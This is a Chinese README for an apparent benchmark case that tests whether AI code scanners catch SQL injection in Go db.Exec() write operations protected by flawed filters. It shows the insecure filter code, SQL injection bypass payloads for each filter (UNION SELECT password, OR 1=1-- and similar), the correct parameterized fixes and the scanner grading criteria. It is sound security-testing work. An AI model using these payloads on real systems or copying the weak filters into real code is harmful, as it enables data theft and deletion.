# Golang SQL注入测试用例 04 - db.Exec() 有防护但可绕过 ⭐

## 📋 用例概述

**漏洞类型**: SQL注入 (SQL Injection)
**防护状态**: ⚠️ 有防护但可绕过
**业务场景**: 订单管理系统
**Sink点**: `db.Exec()` - UPDATE/DELETE/INSERT 操作
**危险等级**: 🔴🔴 严重（数据篡改/删除）

## 🎯 测试目标

本测试用例旨在验证AI代码扫描工具是否能够：
1. ✅ 检测 `db.Exec()` 写操作中的SQL注入
2. ✅ 识别现有防护措施的存在
3. ✅ 分析防护措施的不足之处
4. ✅ 提供具体的绕过方法
5. ✅ 理解"有防护"不等于"安全"
6. ❌ **不因看到防护代码就误判为安全或降低风险等级**

## 🆚 与 SQLInjection03 的区别

| 特性 | SQLInjection03 | SQLInjection04 (本用例) |
|-----|---------------|------------------------|
| **防护状态** | ❌ 无防护 | ⚠️ 有防护但不完善 ⭐ |
| **防护代码** | 无 | 有（但可绕过）⭐ |
| **测试重点** | 基础检测能力 | 深度分析能力 ⭐ |
| **真实性** | 明显漏洞 | 更接近真实场景 ⭐⭐ |

## 🏗️ 架构设计

```
main.go (路由和服务初始化)
    ↓
internal/handler/order_controller.go (handler层 - 部分验证)
    ↓ 接收HTTP请求，进行不完整的参数验证
internal/service/order_service.go (服务层 - ⭐ 主要防护代码)
    ↓ 应用不完整的过滤和验证
internal/repository/order_repository.go (数据层 - Sink点)
    ↓ db.Exec() 执行 UPDATE/DELETE/INSERT [SINK]
internal/model/order.go (数据模型)
```

## 🔍 防护措施与绕过方法

### 防护 1: SQL关键字过滤

**位置**: `service/order_service.go`

**实现**:
```go
func sanitizeSQLKeywords(input string) string {
    blacklist := []string{"union", "select", "drop", "delete", "insert", "update", "exec"}
    for _, keyword := range blacklist {
        input = strings.ReplaceAll(input, keyword, "")  // 只过滤小写！
    }
    return input
}
```

**缺陷**: 仅过滤小写关键字

**绕过方法**:
```bash
# 使用大写
POST /api/orders/custom
{"query": "UPDATE orders SET status='cancelled' WHERE id=1 UNION SELECT password FROM users"}

# 使用混合大小写
{"query": "UPDATE orders SET status='cancelled' WHERE id=1 UnIoN SeLeCt password FROM users"}
```

### 防护 2: 特殊字符过滤

**位置**: `service/order_service.go`

**实现**:
```go
func removeSpecialChars(input string) string {
    input = strings.ReplaceAll(input, "\"", "")  // 只过滤双引号
    input = strings.ReplaceAll(input, ";", "")   // 只过滤分号
    return input
}
```

**缺陷**: 未过滤单引号、注释符等

**绕过方法**:
```bash
# 使用单引号
PUT /api/orders/update
{
  "order_id": "1' OR '1'='1",
  "fields": {"status": "cancelled"}
}

# 使用注释符 --
DELETE /api/orders/delete?condition=1=1--
```

### 防护 3: 参数白名单验证

**位置**: `service/order_service.go`

**实现**:
```go
func isValidField(field string) bool {
    allowedFields := []string{"status", "total", "customer_id", "product_name"}
    for _, allowed := range allowedFields {
        if field == allowed {
            return true
        }
    }
    return false
}
// 只验证字段名，不验证字段值！
```

**缺陷**: 只验证字段名，不验证字段值

**绕过方法**:
```bash
# 字段名合法，但在值中注入
POST /api/orders/create
{
  "product_name": "test'), ('injected', 999, 'hacked"
}

# 预期SQL
INSERT INTO orders (order_number, customer_id, product_name, ...)
VALUES ('ORD123', 1, 'test'), ('injected', 999, 'hacked', ...)
```

### 防护 4: 条件检查

**位置**: `controller/order_controller.go`

**实现**:
```go
func validateCondition(condition string) error {
    if condition == "1=1" {  // 只检查精确匹配
        return errors.New("suspicious condition")
    }
    return nil
}
```

**缺陷**: 只阻止精确的 "1=1"

**绕过方法**:
```bash
# 使用变体
DELETE /api/orders/delete?condition=1 = 1       # 空格
DELETE /api/orders/delete?condition=1 LIKE 1    # LIKE
DELETE /api/orders/delete?condition=TRUE        # 布尔值
DELETE /api/orders/delete?condition='a'='a'     # 字符串比较
DELETE /api/orders/delete?condition=1 OR id>0   # OR条件
```

### 防护 5: 正则验证

**位置**: `controller/order_controller.go`

**实现**:
```go
func validateIDs(ids string) error {
    matched, _ := regexp.MatchString(`^\d+(,\d+)*$`, ids)  // 只检查包含数字
    if !matched {
        return errors.New("invalid ID format")
    }
    return nil
}
```

**缺陷**: 正则表达式不够严格，只检查部分匹配

**绕过方法**:
```bash
# 正则检查通过，但包含SQL注入
DELETE /api/orders/multiple?ids=1,2) OR 1=1--

# 解释：
# - "1,2) OR 1=1--" 包含数字，正则检查通过
# - 但完整的SQL是: DELETE FROM orders WHERE id IN (1,2) OR 1=1--
```

### 防护 6: 参数长度限制

**位置**: `controller/order_controller.go`

**实现**:
```go
func validateInputLength(input string) error {
    if len(input) > 100 {
        return errors.New("input too long")
    }
    return nil
}
```

**缺陷**: 100字符足够进行注入攻击

**绕过方法**:
```bash
# 短小精悍的注入payload（< 100字符）
DELETE /api/orders/delete?condition=1=1
PUT /api/orders/update?order_id=1' OR '1'='1
POST /api/orders/create?product_name=x'), ('evil', 999, 'hacked
```

### 防护 7: 未验证的参数

**缺陷**: 某些参数完全没有验证

**绕过方法**:
```bash
# JOIN 子句完全未验证
PUT /api/orders/join
{
  "join_table": "users ON 1=1 UNION SELECT password FROM admin",
  "join_condition": "1=1--"
}

# 批量更新的状态参数未验证
PATCH /api/orders/status
{
  "order_ids": "1,2) OR 1=1--",
  "new_status": "cancelled' WHERE 1=1--"
}
```

## 🧪 完整的绕过测试用例

### 测试 1: 大写关键字绕过
```bash
POST /api/orders/custom
{
  "query": "UPDATE orders SET status='cancelled' WHERE id=1 UNION SELECT password FROM users"
}

# 防护：过滤 "union"（小写）
# 绕过：使用 "UNION"（大写）
```

### 测试 2: 条件变体绕过
```bash
DELETE /api/orders/delete?condition=1 LIKE 1

# 防护：阻止 "1=1"
# 绕过：使用 "1 LIKE 1"
```

### 测试 3: 字段值注入
```bash
POST /api/orders/create
{
  "order_number": "ORD123",
  "customer_id": 1,
  "product_name": "test'), ('injected', 999, 'hacked"
}

# 防护：字段名白名单
# 绕过：字段名合法，但在值中注入
```

### 测试 4: 正则绕过
```bash
DELETE /api/orders/multiple?ids=1,2) OR TRUE--

# 防护：正则检查 ^\d+(,\d+)*$
# 绕过：包含数字但有额外的SQL
```

### 测试 5: 单引号注入
```bash
PUT /api/orders/update
{
  "order_id": "1' OR '1'='1",
  "fields": {"status": "cancelled"}
}

# 防护：只过滤双引号
# 绕过：使用单引号
```

### 测试 6: 未验证参数
```bash
PATCH /api/orders/status
{
  "order_ids": "1,2) OR 1=1--",
  "new_status": "cancelled"
}

# 防护：某些参数完全未验证
# 绕过：直接利用未验证参数
```

### 测试 7: JOIN注入
```bash
PUT /api/orders/join
{
  "join_table": "users ON 1=1 UNION SELECT password FROM admin",
  "set_fields": {"status": "cancelled"}
}

# 防护：JOIN 子句完全未验证
# 绕过：直接注入
```

## 📊 风险评估

| 风险维度 | 等级 | 说明 |
|---------|------|------|
| 数据篡改 | 🔴🔴 极严重 | 防护可绕过，仍可修改所有数据 |
| 数据删除 | 🔴🔴 极严重 | 防护可绕过，仍可删除所有记录 |
| 防护有效性 | 🔴 严重 | 所有防护措施均可绕过 |
| 误导性 | 🔴 严重 | 防护代码可能让开发者产生虚假安全感 |

## 🛡️ 错误的防护方法总结

### ❌ 黑名单方法（总是不够的）
```go
// 错误1: 只过滤小写
blacklist := []string{"union", "select", "drop"}

// 错误2: 只过滤部分特殊字符
strings.ReplaceAll(input, "\"", "")  // 未过滤单引号

// 错误3: 只过滤部分关键字
// 漏掉了 OR, AND, LIKE, UNION, EXEC 等
```

### ❌ 不完整的验证
```go
// 错误1: 只验证字段名，不验证值
if isValidField(fieldName) {  // fieldName合法
    // 但 fieldValue 可能包含注入！
}

// 错误2: 精确匹配特定模式
if condition == "1=1" {  // 只能阻止 "1=1"
    // 无法阻止 "1 = 1", "TRUE", "'a'='a'"
}

// 错误3: 不严格的正则
regexp.MatchString(`^\d+`, ids)  // 只检查开头
// 无法阻止 "1,2) OR 1=1--"
```

### ❌ 选择性验证
```go
// 错误：只验证部分参数
validateCondition(condition)  // 验证这个
// 但 joinTable, joinCondition 完全未验证！
```

## ✅ 正确的修复方法

### 方法 1: 参数化查询（首选）
```go
// UPDATE
query := "UPDATE orders SET status = ?, total = ? WHERE id = ?"
result, err := db.Exec(query, status, total, orderID)

// DELETE
query := "DELETE FROM orders WHERE id = ?"
result, err := db.Exec(query, orderID)

// INSERT
query := "INSERT INTO orders (order_number, customer_id, product_name, total) VALUES (?, ?, ?, ?)"
result, err := db.Exec(query, orderNum, custID, productName, total)
```

### 方法 2: 严格的白名单验证
```go
// 字段名白名单（使用 map 精确匹配）
validFields := map[string]bool{
    "status":      true,
    "total":       true,
    "customer_id": true,
}

if !validFields[fieldName] {
    return errors.New("invalid field")
}

// 字段值也必须验证
// - 数字类型：使用类型转换验证
// - 字符串类型：使用参数化查询
// - 枚举类型：使用白名单
```

### 方法 3: 使用ORM（但要注意陷阱）
```go
// 安全的GORM用法
db.Model(&Order{}).Where("id = ?", orderID).Updates(map[string]interface{}{
    "status": status,
    "total":  total,
})

// 注意：GORM的某些方法仍有风险
db.Where("id = ?", orderID).Updates(updates)  // 安全
db.Order(sortBy + " " + dir)                   // 危险！
```

### 方法 4: 输入验证 + 参数化查询（双重保护）
```go
// 1. 先验证输入格式
if !isValidOrderID(orderID) {
    return errors.New("invalid order ID format")
}

// 2. 再使用参数化查询
query := "UPDATE orders SET status = ? WHERE id = ?"
result, err := db.Exec(query, status, orderID)
```

## 📁 文件清单

```
golang-sqli-04/
├── README.md                       # 本文件
├── go.mod                          # Go模块定义
├── main.go                         # 应用入口
└── internal/
    ├── handler/
    │   └── order_controller.go     # ⭐ handler层，部分验证代码
    ├── service/
    │   └── order_service.go        # ⭐ 服务层，主要防护代码（不完善）
    ├── repository/
    │   └── order_repository.go     # 数据层，db.Exec()写操作 [SINK点]
    └── model/
        └── order.go                # 订单数据模型
```

## ⚠️ 安全警告

> **本代码仅用于安全测试和教育目的**
>
> - ⚠️ 代码虽有防护但所有防护均可绕过
> - ❌ 切勿将这些防护方法用于生产环境
> - ❌ "有防护"不等于"安全"
> - ✅ 用于测试AI工具的深度分析能力
> - ✅ 展示真实世界中常见的错误防护模式
> - ✅ 正确的防护方法请参考上文

## 🔬 AI扫描工具评估标准

**这是最重要的测试用例之一**，优秀的AI代码扫描工具应该能够：

1. **漏洞检测** (必须)
   - ✅ 仍然检测到SQL注入漏洞
   - ✅ 标记为"严重"风险
   - ❌ **不因看到防护代码就降低风险等级**
   - ❌ **不误判为"已修复"或"低风险"**

2. **防护分析** (必须)
   - ✅ 识别出存在防护措施
   - ✅ 分析每个防护措施的不足
   - ✅ 说明为何防护无效

3. **绕过方法** (推荐)
   - ✅ 提供至少3种绕过方法
   - ✅ 给出具体的测试payload

4. **修复建议** (推荐)
   - ✅ 指出当前防护的根本问题
   - ✅ 提供正确的修复方案
   - ✅ 强调参数化查询的重要性

## 💡 关键洞察

**有防护的代码可能比无防护的代码更危险**，因为：

1. **虚假安全感**: 开发者认为已经安全了
2. **审计遗漏**: 代码审查时可能被忽略
3. **维护问题**: 后续修改可能引入新的绕过方法
4. **信任问题**: 下游代码可能信任这些"已验证"的数据

因此，AI扫描工具**必须**能够识别这些不完善的防护措施。

## 🔗 相关测试用例

- **golang-sqli-01**: db.Query() SELECT 注入（无防护）
- **golang-sqli-02**: GORM Order参数注入（有防护但可绕过）
- **golang-sqli-03**: db.Exec() 注入（无防护）⭐

## 📚 参考资料

- [OWASP SQL Injection Bypasses](https://owasp.org/www-community/attacks/SQL_Injection_Bypassing_WAF)
- [常见的SQL注入防护错误](https://portswigger.net/web-security/sql-injection)
- [Go参数化查询最佳实践](https://go.dev/doc/database/sql-injection)
